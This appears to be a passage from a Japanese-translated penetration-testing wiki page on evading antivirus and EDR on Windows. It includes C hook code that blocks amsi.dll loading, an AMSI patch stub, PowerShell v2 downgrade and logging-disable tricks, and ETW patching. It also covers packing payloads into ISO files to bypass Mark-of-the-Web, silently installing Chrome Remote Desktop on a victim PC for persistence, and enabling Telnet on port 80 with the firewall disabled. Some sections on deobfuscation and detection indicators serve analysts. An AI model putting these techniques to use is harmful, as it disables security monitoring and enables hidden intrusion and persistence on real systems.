確認されたスタブのバイト列は`41 C7 00 01 00 00 00 33 C0 C3`です。`r8`の結果ポインターに**1**を書き込み、`eax`に**0**を返します。したがって、スキャン結果が`AMSI_RESULT_CLEAN`（0）だという報告上の主張は、戻り値の`S_OK`と出力列挙値を混同しています。ドキュメントに記載された`AMSI_RESULT`の順序では、結果**1**は`AMSI_RESULT_NOT_DETECTED`です。検出しきい値は下回っています。<sup>[[51]](#references)[[52]](#references)[[53]](#references)</sup>

### <span class="translation-source-anchor" id="blocking-amsi-by-preventing-amsidll-load-ldrloaddll-hook"></span>amsi.dllの読み込みを防いでAMSIをブロックする（LdrLoadDllフック）

AMSIは、現在のプロセスに`amsi.dll`が読み込まれた後にのみ初期化されます。堅牢で言語に依存しない回避策は、`ntdll!LdrLoadDll`にユーザーモードフックを設置し、要求されたモジュールが`amsi.dll`の場合にエラーを返すことです。その結果、AMSIは読み込まれず、そのプロセスではスキャンが行われません。<sup>[[23]](#references)</sup>

実装の概要（x64 C/C++の疑似コード）：
```c
#include <windows.h>
#include <winternl.h>

typedef NTSTATUS (NTAPI *pLdrLoadDll)(PWSTR, ULONG, PUNICODE_STRING, PHANDLE);
static pLdrLoadDll realLdrLoadDll;

NTSTATUS NTAPI Hook_LdrLoadDll(PWSTR path, ULONG flags, PUNICODE_STRING module, PHANDLE handle){
    if (module && module->Buffer){
        UNICODE_STRING amsi; RtlInitUnicodeString(&amsi, L"amsi.dll");
        if (RtlEqualUnicodeString(module, &amsi, TRUE)){
            // Pretend the DLL cannot be found → AMSI never initialises in this process
            return STATUS_DLL_NOT_FOUND; // 0xC0000135
        }
    }
    return realLdrLoadDll(path, flags, module, handle);
}

void InstallHook(){
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    realLdrLoadDll = (pLdrLoadDll)GetProcAddress(ntdll, "LdrLoadDll");
    // Apply inline trampoline or IAT patching to redirect to Hook_LdrLoadDll
    // e.g., Microsoft Detours / MinHook / custom 14‑byte jmp thunk
}
```
説明
- PowerShell、WScript/CScript、カスタムローダーなど、AMSIを読み込むあらゆるものに対して機能します。
- 長いコマンドラインの痕跡を避けるには、標準入力経由でスクリプトを渡す方法（`PowerShell.exe -NoProfile -NonInteractive -Command -`）と組み合わせてください。
- LOLBin経由で実行されるローダー（例：`regsvr32`が`DllRegisterServer`を呼び出すケース）での使用が確認されています。

**[https://github.com/Flangvik/AMSI.fail](https://github.com/Flangvik/AMSI.fail)** ツールはAMSIを回避するスクリプトも生成します。
**[https://amsibypass.com/](https://amsibypass.com/)** ツールも、ユーザー定義関数、変数、文字式をランダム化し、PowerShellキーワードの大文字・小文字をランダムに変更してシグネチャを回避するAMSI回避スクリプトを生成します。

**検出されたシグネチャを削除する**

現在のプロセスのメモリから検出されたAMSIシグネチャを削除するには、**[https://github.com/cobbr/PSAmsi](https://github.com/cobbr/PSAmsi)** や **[https://github.com/RythmStick/AMSITrigger](https://github.com/RythmStick/AMSITrigger)** などのツールを使用できます。このツールは、現在のプロセスのメモリをスキャンしてAMSIシグネチャを探し、それをNOP命令で上書きすることで、メモリから実質的に削除します。

**AMSIを使用するAV/EDR製品**

AMSIを使用するAV/EDR製品の一覧は、**[https://github.com/subat0mik/whoamsi](https://github.com/subat0mik/whoamsi)** で確認できます。

**PowerShellバージョン2を使用する**
PowerShellバージョン2を使用するとAMSIが読み込まれないため、AMSIによるスキャンを受けずにスクリプトを実行できます。次のようにします。

```bash
powershell.exe -version 2
```

## <span class="translation-source-anchor" id="ps-logging"></span>PSロギング

PowerShellのロギングは、システム上で実行されたすべてのPowerShellコマンドを記録できる機能です。監査やトラブルシューティングに役立つ一方、**検出を回避したい攻撃者にとっては問題**となることもあります。

PowerShellのロギングを回避するには、次の手法を使用できます。

- **PowerShellのトランスクリプションとモジュールのロギングを無効にする**：この目的には[https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs](https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs)などのツールを使用できます。
- **PowerShellバージョン2を使用する**：PowerShellバージョン2を使用するとAMSIが読み込まれないため、AMSIによるスキャンを受けずにスクリプトを実行できます。次のようにします。`powershell.exe -version 2`
- **アンマネージドPowerShellセッションを使用する**：`powershell.exe`を起動せずにPowerShellをホストするには、[UnmanagedPowerShell](https://github.com/leechristensen/UnmanagedPowerShell)を使用します（Cobalt Strikeの`powerpick`で使われている手法です）。これにより、`powershell.exe`プロセスに固有の制御は回避できますが、AMSI、スクリプトブロックのロギング、その他すべてのPowerShell防御が自動的に無効になるわけではありません。保護範囲はランタイムとホストの実装によって異なります。


## <span class="translation-source-anchor" id="obfuscation"></span>難読化

> [!TIP]
> いくつかの難読化手法ではデータを暗号化しますが、これによりバイナリのエントロピーが増加し、AVやEDRに検出されやすくなります。この点に注意し、暗号化は機密性の高い、または隠す必要があるコードの特定の箇所にのみ適用することを検討してください。

### <span class="translation-source-anchor" id="deobfuscating-confuserex-protected-net-binaries"></span>ConfuserExで保護された.NETバイナリの難読化解除

ConfuserEx 2（または商用フォーク）を使用するマルウェアを解析する際には、逆コンパイラやサンドボックスを妨げる複数の保護レイヤーに遭遇することがよくあります。以下のワークフローを使うと、ほぼ**元のILを復元**でき、その後、dnSpyやILSpyなどのツールでC#に逆コンパイルできます。<sup>[[10]](#references)</sup>

1.  改ざん防止機能の除去 – ConfuserExはすべての*メソッド本体*を暗号化し、*モジュール*の静的コンストラクター（`<Module>.cctor`）内で復号します。また、PEチェックサムも変更されるため、バイナリに変更を加えるとクラッシュします。**AntiTamperKiller**を使用して、暗号化されたメタデータテーブルを特定し、XORキーを復元して、クリーンなアセンブリを書き出します。
   ```bash
   # https://github.com/wwh1004/AntiTamperKiller
   python AntiTamperKiller.py Confused.exe Confused.clean.exe
   ```
   出力には、6つの改ざん防止パラメーター（`key0-key3`、`nameHash`、`internKey`）が含まれます。これらは独自のアンパッカーを作成する際に役立ちます。

2.  シンボルと制御フローの復元 – *クリーンな*ファイルを**de4dot-cex**（ConfuserExに対応したde4dotのフォーク）に渡します。
   ```bash
   de4dot-cex -p crx Confused.clean.exe -o Confused.de4dot.exe
   ```
   オプション：
     • `-p crx` – ConfuserEx 2プロファイルを選択します
     • de4dotは制御フローの平坦化を解除し、元の名前空間、クラス、変数名を復元して、定数文字列を復号します。

3.  プロキシ呼び出しの除去 – ConfuserExは、逆コンパイルをさらに妨げるため、直接のメソッド呼び出しを軽量なラッパー（いわゆる*プロキシ呼び出し*）に置き換えます。**ProxyCall-Remover**を使ってこれらを削除します。
   ```bash
   ProxyCall-Remover.exe Confused.de4dot.exe Confused.fixed.exe
   ```
   この手順の後、難読化されたラッパー関数（`Class8.smethod_10`、…）ではなく、`Convert.FromBase64String`や`AES.Create()`のような通常の.NET APIが確認できるはずです。

4.  手動でのクリーンアップ – 生成されたバイナリをdnSpyで実行し、大きなBase64データや`RijndaelManaged`/`TripleDESCryptoServiceProvider`の使用箇所を検索して、*本物の*ペイロードを特定します。多くの場合、マルウェアはTLVエンコードされたバイト配列として、`<Module>.byte_0`内に初期化して格納しています。

上記の手順では、悪意のあるサンプルを実行すること**なく**実行フローを復元できます。オフラインのワークステーションで作業する場合に便利です。

> 🛈  ConfuserExは`ConfusedByAttribute`というカスタム属性を生成します。この属性はIOCとして利用でき、サンプルの自動トリアージに役立ちます。

#### <span class="translation-source-anchor" id="one-liner"></span>ワンライナー
```bash
autotok.sh Confused.exe  # wrapper that performs the 3 steps above sequentially
```

---

- [**InvisibilityCloak**](https://github.com/h4wkst3r/InvisibilityCloak)**：C#難読化ツール**
- [**Obfuscator-LLVM**](https://github.com/obfuscator-llvm/obfuscator)：このプロジェクトの目的は、[LLVM](http://www.llvm.org/)コンパイルスイートのオープンソースフォークを提供し、[コード難読化](<http://en.wikipedia.org/wiki/Obfuscation_(software)>)と改ざん防止によってソフトウェアのセキュリティを強化することです。
- [**ADVobfuscator**](https://github.com/andrivet/ADVobfuscator)：ADVobfuscatorは、外部ツールを使わず、コンパイラも変更せずに、`C++11/14`言語を使ってコンパイル時に難読化コードを生成する方法を示します。
- [**obfy**](https://github.com/fritzone/obfy)：C++テンプレートメタプログラミングフレームワークで生成した難読化された処理の層を追加し、アプリケーションの解析を試みる人の作業を少し難しくします。
- [**Alcatraz**](https://github.com/weak1337/Alcatraz)：Alcatrazは、.exe、.dll、.sysなど、さまざまなPEファイルを難読化できるx64バイナリ難読化ツールです
- [**metame**](https://github.com/a0rtega/metame)：Metameは、任意の実行ファイル向けのシンプルなメタモーフィックコードエンジンです。
- [**ropfuscator**](https://github.com/ropfuscator/ropfuscator)：ROPfuscatorは、ROP（リターン指向プログラミング）を用いて、LLVM対応言語のコードを細粒度で難読化するフレームワークです。ROPfuscatorは、通常の命令をROPチェーンに変換することでアセンブリコードレベルでプログラムを難読化し、通常の制御フローという自然な概念を覆します。
- [**Nimcrypt**](https://github.com/icyguider/nimcrypt)：Nimcryptは、Nimで書かれた.NET PEクリプターです。
- [**inceptor**](https://github.com/klezVirus/inceptor)：Inceptorは、既存のEXE/DLLをシェルコードに変換して読み込むことができます

### <span class="translation-source-anchor" id="llvm-compiler-assisted-per-function-self-masking"></span>LLVMコンパイラ支援による関数単位の自己マスキング

インプラント全体をスリープ中だけマスキングするのではなく、LLVM X86バックエンドを変更して、選択した関数が非アクティブな間は常にXORマスキングされた状態にできます。Function PeekabooのPoCは、デマングル後の名前に`REG_`を含む関数を選び、最終的なマシンコードの前後に位置独立のエントリ／終了スタブを挿入し、共有のマスキングハンドラーを`.text`に1つ出力します。ソースレベルのシグネチャとWindows x64の呼び出し規約は変更されません。<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="backend-control-flow-transformation"></span>バックエンドでの制御フロー変換

この変換では**出力されるすべてのreturn命令**を対象にし、正確なx86レイアウトを把握する必要があるため、命令選択と最適化の後に行います。出力前の`MachineFunctionPass`で最後の`MachineInstr::isReturn()`を見つけて削除し、最終経路が追加されたエピローグへフォールスルーするようにします。また、それ以前のreturn命令は`JMP_1 handler`に置き換えます。各return命令の前にある、コンパイラが生成したスタック／フレームの後処理はそのまま残し、return命令自体だけをリダイレクトしてください。<sup>[[38]](#references)[[39]](#references)</sup>

`X86AsmPrinter::emitFunctionBodyStart()`と`emitFunctionBodyEnd()`は関数ごとのスタブを出力し、`emitEndOfAsmFile()`はハンドラーを出力します。各出力段階で共有されるシンボルにより、プロローグの分岐先として後続のエピローグを指定できます。手動でnear `je`を出力する場合は、`0F 84`に続けて、4バイトのMC式`target - address_after_je`を書き込みます。ハンドラーへの呼び出しやジャンプは、代わりに`MCInst`オブジェクト（`CALL64pcrel32`および`JMP_1`）として出力できます。何も変更していない場合、パスは選択されなかった関数に対して`false`を返す必要がありますが、PoCはその経路で誤って`true`を返します。<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="metadata-and-pre-crt-initialization"></span>メタデータとCRT前の初期化

PoCはXORキーと、ローダーによって再配置される関数ポインターおよび実行時の長さを含む16バイトのレコードを`.funcmeta`に配置します。Cのフィールドは`uint32_t`ですが、ハンドラーはレコードのオフセット`+8`にあるQWORDを読み込み、長さとそのパディングを消費して、レコードを`0x10`ずつ進めます。PEセクション名は8バイトしか使えないため、実行時の検索では`.funcmet`として認識されます。外部パッチャーは実行可能な`.stub`を追加し、元のエントリポイントRVAをそのスタブに保存して、`AddressOfEntryPoint`を書き換えます。PICスタブは`gs:[0x60]` → `[PEB+0x10]`からイメージベースを取得し、PE32+のインポートをたどって、すでにインポート済みの`VirtualProtect`を解決し、CRTより前に実行されます。<sup>[[38]](#references)[[39]](#references)</sup>

初期化では`gs:[0xE8]`にセンチネルを設定し、すべてのメタデータ関数を呼び出します。常に読み取り可能なプロローグは、関数の開始位置を`gs:[0xF0]`に記録し、センチネルを検出すると、まだ暗号化されていない本体をスキップします。続いてエピローグは`call handler`を使います。ハンドラーが13個のレジスター（`0x68`バイト）を保存した後、`[rsp+0x68]`にあるリターンアドレスは変換後の関数の末尾を指すため、`end - start`をそのメタデータレコードに書き込めます。すべての本体がマスクされた後、スタブはセンチネルをクリアし、`ImageBase + original_entry_point_RVA`へジャンプします。<sup>[[38]](#references)[[39]](#references)</sup>

通常の呼び出し時には、プロローグが同じ対称ハンドラーを呼び出して本体を復号します。最後の経路は追加されたエピローグへそのまま進み、それより前のリターンはすべて共有ハンドラーへ直接ジャンプします。通常のエピローグも`call`ではなく`jmp handler`を使うため、再マスク後にハンドラーの`ret`が呼び出し元のリターンアドレスを消費し、関数の戻り値を`RAX`に保持します。<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="masking-primitive-and-analysis-indicators"></span>マスキングの仕組みと解析上の指標

ハンドラーは現在のレコードを見つけ、固定長の可視プロローグ（このビルドでは`0x46`バイト）をスキップし、残りの領域を`PAGE_EXECUTE_READWRITE`に変更して、キーの下位バイトで1バイトずつXORし、その後`PAGE_EXECUTE_READ`に設定します。したがって、同じループが関数への進入時に復号し、通常の終了時には毎回暗号化します。<sup>[[38]](#references)[[39]](#references)</sup>

この設計を示す識別力の高い指標は次のとおりです。<sup>[[38]](#references)[[39]](#references)</sup>

- 実行可能な`.stub`内のエントリポイントと、キーおよび再配置された`.text`ポインターを格納する`.funcmet`セクション。
- CRT実行前のPEB、インポートテーブル、セクションテーブルの解析と、それに続く各メタデータポインター経由の呼び出し。
- 同一の`call`/`pop`によるPICプロローグと、1つのハンドラーへリダイレクトされた多数のリターン箇所。
- `gs:[0xE8]`、`gs:[0xF0]`、`gs:[0xF8]`に書き込み、その後、`VirtualProtect`による切り替えを繰り返し、イメージにマップされた実行可能ページにバイト単位でXORを書き込みます。

これはメモリスキャナーを回避するものであり、暗号学的な保護ではありません。パッチ適用済みファイルには元の平文の本体が残っており、デバッガーで`VirtualProtect`またはXORループにブレークポイントを設定すれば、実行中の関数をダンプできます。1バイトのXOR、読み取り可能なメタデータ、固定された`0x46`の境界によって、オフラインでの復元も容易です。<sup>[[38]](#references)[[39]](#references)</sup>

> [!WARNING]
> PoCのTEBスロットはスレッドごとですが、変更されたコードページはプロセス全体で共有されます。そのため、並行実行や再帰的な呼び出しがあると、別の呼び出しが実行中に命令が再び切り替わる可能性があります。また、例外や非ローカルな終了によって、再マスキングが行われないこともあります。堅牢な実装では、切り替えを同期し、`lpflOldProtect`を通じて実際に返された保護属性を復元し、スタブの長さをハードコードせず、x64のスタックアラインメントについて`call`と`jmp`の両経路を監査し、実行可能バイトを書き換えた後に`FlushInstructionCache`を呼び出す必要があります。Microsoftは、実行可能コードを変更した場合の命令キャッシュの整合性維持は呼び出し元の責任であると明示しています。<sup>[[38]](#references)[[39]](#references)[[40]](#references)</sup>

## <span class="translation-source-anchor" id="smartscreen--motw"></span>SmartScreenとMoTW

インターネットから一部の実行ファイルをダウンロードして実行する際に、この画面を見たことがあるかもしれません。

Microsoft Defender SmartScreenは、潜在的に悪意のあるアプリケーションの実行からエンドユーザーを保護することを目的としたセキュリティ機能です。

<figure><img src="../images/image (664).png" alt=""><figcaption></figcaption></figure>

SmartScreenは主にレピュテーションベースの方式で動作します。つまり、ダウンロード数の少ないアプリケーションではSmartScreenが起動し、警告を表示してエンドユーザーによるファイルの実行を阻止します（ただし、「詳細情報」→「実行」をクリックすれば、ファイルを実行できます）。

**MoTW**（Mark of the Web）は、Zone.Identifierという名前の[NTFS代替データストリーム](<https://en.wikipedia.org/wiki/NTFS#Alternate_data_stream_(ADS)>)で、インターネットからファイルをダウンロードすると、ダウンロード元のURLとともに自動的に作成されます。

<figure><img src="../images/image (237).png" alt=""><figcaption><p>インターネットからダウンロードしたファイルのZone.Identifier ADSを確認します。</p></figcaption></figure>

> [!TIP]
>  **信頼された**署名証明書で署名された実行ファイルでは、**SmartScreenは起動しない**点に注意してください。

ペイロードにMark of the Webが付与されないようにする非常に効果的な方法は、ISOなどのコンテナーに格納することです。Mark-of-the-Web（MOTW）は**NTFS以外**のボリュームには**適用できない**ためです。

<figure><img src="../images/image (640).png" alt=""><figcaption></figcaption></figure>

[**PackMyPayload**](https://github.com/mgeeky/PackMyPayload/)は、Mark-of-the-Webを回避するため、ペイロードを出力コンテナーにパッケージ化するツールです。

使用例：

```bash
PS C:\Tools\PackMyPayload> python .\PackMyPayload.py .\TotallyLegitApp.exe container.iso

+      o     +              o   +      o     +              o
    +             o     +           +             o     +         +
    o  +           +        +           o  +           +          o
-_-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-_-_-_-_-_-_-_,------,      o
   :: PACK MY PAYLOAD (1.1.0)       -_-_-_-_-_-_-|   /\_/\
   for all your container cravings   -_-_-_-_-_-~|__( ^ .^)  +    +
-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-__-_-_-_-_-_-_-''  ''
+      o         o   +       o       +      o         o   +       o
+      o            +      o    ~   Mariusz Banach / mgeeky    o
o      ~     +           ~          <mb [at] binary-offensive.com>
    o           +                         o           +           +

[.] Packaging input file to output .iso (iso)...
Burning file onto ISO:
    Adding file: /TotallyLegitApp.exe

[+] Generated file written to (size: 3420160): container.iso
```

[PackMyPayload](https://github.com/mgeeky/PackMyPayload/)を使用してペイロードをISOファイルに格納し、SmartScreenを回避するデモを紹介します。

<figure><img src="../images/packmypayload_demo.gif" alt=""><figcaption></figcaption></figure>

## ETW

Event Tracing for Windows（ETW）は、アプリケーションやシステムコンポーネントが**イベントを記録**できる、Windowsの強力なログ機能です。ただし、セキュリティ製品が悪意のある活動を監視・検出するために利用することもあります。

AMSIを無効化（回避）する方法と同様に、ユーザースペースプロセスの **`EtwEventWrite`** 関数を即座に戻らせ、イベントを一切記録させないこともできます。これは、メモリ内の関数にパッチを適用して即座に戻るようにし、そのプロセスのETWログを実質的に無効化することで実現します。

詳しくは **[https://blog.xpnsec.com/hiding-your-dotnet-etw/](https://blog.xpnsec.com/hiding-your-dotnet-etw/)と[https://github.com/repnz/etw-providers-docs/](https://github.com/repnz/etw-providers-docs/)** をご覧ください。<sup>[[33]](#references)[[34]](#references)</sup>


## <span class="translation-source-anchor" id="c-assembly-reflection"></span>C#アセンブリのリフレクション

C#バイナリをメモリに読み込む手法は以前から知られており、AVに検知されずに侵入後のツールを実行する非常に有効な方法として、今も広く使われています。

ペイロードはディスクに触れることなく直接メモリに読み込まれるため、プロセス全体を対象にAMSIをパッチするだけで済みます。

ほとんどのC2フレームワーク（Sliver、Covenant、Metasploit、Cobalt Strike、Havocなど）には、C#アセンブリをメモリ上で直接実行する機能がすでに備わっていますが、その方法はいくつかあります。

- **フォーク\&実行**

これは**新たな使い捨てプロセスを起動し**、そのプロセスに侵入後の悪意あるコードを注入して実行し、処理が終わったら新しいプロセスを終了させる方法です。この方法には利点と欠点の両方があります。Fork and Run方式の利点は、実行がBeaconインプラントプロセスの**外部**で行われることです。つまり、侵入後の操作で何か問題が起きたり検知されたりした場合、**インプラントが生き残る** **可能性がはるかに高く**なります。一方、欠点は**検知される可能性が高く**なることで、検知するのは**振る舞い検知**です。

<figure><img src="../images/image (215).png" alt=""><figcaption></figcaption></figure>

- **インライン**

これは、侵入後の悪意あるコードを**自身のプロセス内に**注入する方法です。この方法なら、新しいプロセスを作成してAVにスキャンされるのを避けられますが、欠点は、ペイロードの実行中に問題が発生してクラッシュする可能性があるため、**ビーコンを失う** **可能性がはるかに高くなる**ことです。

<figure><img src="../images/image (1136).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> C#アセンブリの読み込みについて詳しく知りたい場合は、こちらの記事[https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/](https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/)をご覧ください。また、彼らのInlineExecute-Assembly BOF（[https://github.com/xforcered/InlineExecute-Assembly](https://github.com/xforcered/InlineExecute-Assembly)）もご覧ください。

C#アセンブリは**PowerShellから**読み込むこともできます。[Invoke-SharpLoader](https://github.com/S3cur3Th1sSh1t/Invoke-SharpLoader)と[S3cur3th1sSh1tの動画](https://www.youtube.com/watch?v=oe11Q-3Akuk)をご覧ください。

## <span class="translation-source-anchor" id="nativeaot-webassembly-repackaging-of-net-tools-wasmforge"></span>NativeAOTによる.NETツールのWebAssembly再パッケージング（WasmForge）

通常の`execute-assembly`手法では、識別可能なMSILが残り、最終的にCLRが初期化されます。**WasmForge**は実行基盤そのものを変更します。C#プロジェクトを実験的なNativeAOT-LLVM WASIターゲットへ移行し、事前にWebAssemblyへコンパイルしたうえで、そのモジュールをWazeroベースのWindows PEホストに埋め込みます。生成されたプロセスは対象環境のCLR、JIT、`dotnet`ホストを必要としないため、マネージドアセンブリ名、CLRの読み込み、AMSI、.NET ETWだけに基づくルールでは直接検知できなくなります。これは回避・パッケージング手法であり、権限境界のバイパスではありません。ゲストは元のツールと同じ権限を持ち、OS上での挙動も変わりません。<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="building-a-c-project"></span>C#プロジェクトのビルド

推奨されるビルド方法は、.NET 10 SDK、NativeAOT-LLVMワークロード、WASI SDK 24.0、リンカー、署名に必要な依存関係が含まれる、プロジェクトのDocker環境を使うことです。`.csproj`は自動検出され、ワンショットビルドで移行、互換性パッチの適用、WASMコンパイル、PEの生成、署名を行います。<sup>[[45]](#references)</sup>

```bash
# From the WasmForge repository
make docker-build
make docker-run DOCKER_SRC=/path/to/Seatbelt DOCKER_PROJECT=seatbelt

# Equivalent direct build when all prerequisites are installed
GOOS=windows GOARCH=amd64 ./wasmforge build --win32-apis \
  -o seatbelt.exe /path/to/Seatbelt/Seatbelt/
```

トラブルシューティングや生成コードの確認を行う場合は、処理を`wasmforge dotnet-migrate <dir>`、`wasmforge dotnet-patch <dir>`、`dotnet publish -c Release -r wasi-wasm`、最後の`wasmforge build --wasm <module> --nativeaot --win32-apis -o <output.exe>`に分けて実行します。ビルドイメージではさらに`wasm-component-ld`ラッパーを使い、WASI Preview 2のコンポーネントエンコーディングを回避して、埋め込みランタイムが想定する通常のモジュールを生成します。<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="bridging-wasm32-c-to-x64-win32"></span>wasm32のC#とx64 Win32の橋渡し

これは透過的な再コンパイルではありません。NativeAOT-WASIではWindows向けのBCL機能が利用できない、または変更されており、wasm32のゲストは通常4バイトのポインタ領域を割り当てる一方、x64 APIは8バイトのポインタを返すことがあります。WasmForgeは、次の生成レイヤーによって両方の問題に対処します。<sup>[[44]](#references)</sup>

1. ソースパッチャーはAOT固有のセマンティクスの違いを修正し、レジストリ、パイプ、WMI、ID、ディレクトリサービス、ファイルバージョン、LSAなど、サポートされていない呼び出しを`Wf*`ヘルパーにリダイレクトします。
2. P/InvokeスキャナーはNativeAOTの`DirectPInvoke`マッピングを生成し、`[DllImport]`呼び出しが、ゲスト内で宣言されたDLLを動的に読み込むのではなく、リンク済みのCブリッジシンボルにバインドされるようにします。
3. ホストを参照するポインターには、C#では`ulong`、Cでは`uint64_t`を使用します。汎用ディスパッチャーが呼び出しをホストのWin32ハンドラーに転送し、`out8_mask`は、上位半分を保持する必要がある、真の8バイト出力スロットを示します。マークされていないwasm32形式の出力にはスナップショット／復元による保護を適用し、x64の書き込みが隣接する4バイトを破損しないようにします。
4. 汎用システムコールのディスパッチに適さない操作は、専用のホストブリッジが処理します。たとえば、LSAチケットキャッシュへのアクセス、構造化された結果を伴うKerberos／BCrypt操作、TCPによるKDC通信、LDAPクエリなどです。

たとえば、`version.dll!VerQueryValueW`用のラッパーは4つのホストアドレスを渡し、値ポインターと長さが8バイトの出力スロットであるため、ビット2と3（`0xC`）を設定します。ラッパー自体は汎用のままで、DLL名、エクスポート名、引数、マスクを`wf_call_v2`に渡します。ホストはポインターを変換してネイティブAPIを呼び出します。<sup>[[44]](#references)</sup>

```c
uint32_t version_VerQueryValueW_v2(uint64_t block, uint64_t subblock,
    uint64_t value_out, uint64_t length_out) {
    return (uint32_t)wf_call_v2("version.dll", "VerQueryValueW", 4,
        0xC, block, subblock, value_out, length_out);
}
```

### <span class="translation-source-anchor" id="limitations-and-detection-pivots"></span>制限事項と検出の手掛かり

リフレクションを多用するコード、動的なアセンブリ読み込み、任意のネイティブコールバック、WASMメモリに返される複雑なx64構造体には、ツールごとのパッチが必要になる場合や、完全に失敗する場合があります。汎用WASI Preview 2ソケットも何もしないスタブに到達する可能性があるため、対応ツールではプロトコル固有のホストシムを使用します。機能が同等だと決めつけず、各コマンドをネイティブビルドと照合して検証してください。<sup>[[44]](#references)[[45]](#references)</sup>

この手法はテレメトリを変化させるものであり、ペイロードを不可視にするものではありません。検出の手掛かりとしては、WASMモジュールを含む、または生成するPE、Wazeroに似たランタイムの動作、ホスト／ゲスト間での通常とは異なるメモリ割り当てやコピー、汎用的なWin32直接ディスパッチ、署名やPEリソースの異常、さらにその結果として生じるAPI呼び出しやネットワーク通信に着目できます。したがって、CLRの読み込み、AMSI、.NET ETWのイベントがないことを、プロセスが無害である証拠と見なすべきではありません。<sup>[[44]](#references)</sup>

## <span class="translation-source-anchor" id="using-other-programming-languages"></span>その他のプログラミング言語の利用

[**https://github.com/deeexcee-io/LOI-Bins**](https://github.com/deeexcee-io/LOI-Bins)で提案されているように、侵害されたマシンから、攻撃者が管理するSMB共有にインストールされたインタープリター環境**へアクセスできるようにすることで、他の言語を使って悪意のあるコードを実行できます**。

インタープリターバイナリとSMB共有上の環境へのアクセスを許可すると、侵害されたマシンのメモリ内で、これらの言語を使って**任意のコードを実行できます**。

リポジトリには、Defenderは引き続きスクリプトをスキャンするものの、Go、Java、PHPなどを活用すれば**静的シグネチャを回避する柔軟性が高まる**と記されています。これらの言語で難読化していないランダムなリバースシェルスクリプトをテストしたところ、成功したとのことです。

## <span class="translation-source-anchor" id="webassembly-re-hosting-for-static-analysis-evasion"></span>静的解析の回避を目的としたWebAssemblyの再ホスト

<a id="bridging-linear-memory-to-native-apis"></a>
<a id="per-build-wasm-vm-polymorphism"></a>
<a id="camouflaging-the-outer-go-executable"></a>

{{#ref}}
virtualized-payload-execution.md#webassembly-re-hosting-for-static-analysis-evasion
{{#endref}}

## <span class="translation-source-anchor" id="tokenstomping"></span>トークンストンピング

トークンストンピングは、EDRやAVなどのセキュリティ製品のアクセストークンを操作する手法です。トークンの権限を下げると、プロセスを実行状態に保ったまま、権限を必要とする検査や修復の操作を実行できないようにできます。

これを防ぐため、Windowsでは、外部プロセスがセキュリティプロセスのトークンに対するハンドルを取得することを**阻止できます**。

- [**https://github.com/pwn1sher/KillDefender/**](https://github.com/pwn1sher/KillDefender/)
- [**https://github.com/MartinIngesen/TokenStomp**](https://github.com/MartinIngesen/TokenStomp)
- [**https://github.com/nick-frischkorn/TokenStripBOF**](https://github.com/nick-frischkorn/TokenStripBOF)

## <span class="translation-source-anchor" id="using-trusted-software"></span>信頼できるソフトウェアの利用

### <span class="translation-source-anchor" id="chrome-remote-desktop"></span>Chrome リモート デスクトップ

[**こちらのブログ記事**](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide)で説明されているように、被害者のPCにChrome Remote Desktopをインストールして、それを使って乗っ取り、永続化するのは簡単です。<sup>[[35]](#references)</sup>
1. https://remotedesktop.google.com/,からダウンロードし、「SSH 経由でセットアップ」をクリックしてから、Windows用のMSIファイルをクリックしてダウンロードします。
2. 被害者のPCでインストーラーをサイレント実行します（管理者権限が必要です）：`msiexec /i chromeremotedesktophost.msi /qn`
3. Chrome Remote Desktopのページに戻って「次へ」をクリックします。ウィザードで認証を求められたら、「認証」ボタンをクリックして続行します。
4. 必要な箇所を調整して、提示されたコマンドを実行します：`"%PROGRAMFILES(X86)%\Google\Chrome Remote Desktop\CurrentVersion\remoting_start_host.exe" --code="YOUR_UNIQUE_CODE" --redirect-url="https://remotedesktop.google.com/_/oauthredirect" --name=%COMPUTERNAME% --pin=111111` （`--pin`パラメーターを使うと、GUIを使用せずにPINを設定できます。）
 

## <span class="translation-source-anchor" id="advanced-evasion"></span>高度な回避

{{#ref}}
virtualized-payload-execution.md
{{#endref}}

回避は非常に複雑なテーマです。1つのシステム内でも、さまざまなテレメトリソースを考慮しなければならない場合があるため、成熟した環境で完全に検知を免れるのはほぼ不可能です。

攻撃対象となる環境には、それぞれ固有の強みと弱みがあります。

高度な回避手法への足がかりを得るために、[@ATTL4S](https://twitter.com/DaniLJ94)によるこちらの講演をぜひご覧ください。


{{#ref}}
https://vimeo.com/502507556?embedded=true&owner=32913914&source=vimeo_logo
{{#endref}}

こちらも、回避の多層防御についての[@mariuszbit](https://twitter.com/mariuszbit)による素晴らしい講演です。


{{#ref}}
https://www.youtube.com/watch?v=IbA7Ung39o4
{{#endref}}

## <span class="translation-source-anchor" id="old-techniques"></span>**従来の手法**

### <span class="translation-source-anchor" id="check-which-parts-defender-finds-as-malicious"></span>**Defenderが悪意のあるものと判定する部分を確認する**

[**ThreatCheck**](https://github.com/rasta-mouse/ThreatCheck)を使うと、**バイナリの一部を削除**しながら、**Defenderが悪意のあるものと判定する部分を特定**して、該当箇所を切り分けられます。\
同じ**処理を行う別のツールは** [**avred**](https://github.com/dobin/avred)です。ウェブ上でサービスを利用できます：[**https://avred.r00ted.ch/**](https://avred.r00ted.ch/)

### <span class="translation-source-anchor" id="telnet-server"></span>**Telnetサーバー**

Windows 10より前のWindowsには、次のようにインストールできる**Telnetサーバー**が付属していました（管理者権限が必要です）：

```bash
pkgmgr /iu:"TelnetServer" /quiet
```

システム起動時に**起動**するように設定し、今すぐ**実行**します：

```bash
sc config TlntSVR start= auto obj= localsystem
```

**Telnetのポートを変更**し（ステルス化）、ファイアウォールを無効にします：

```
tlntadmn config port=80
netsh advfirewall set allprofiles state off
```

### UltraVNC

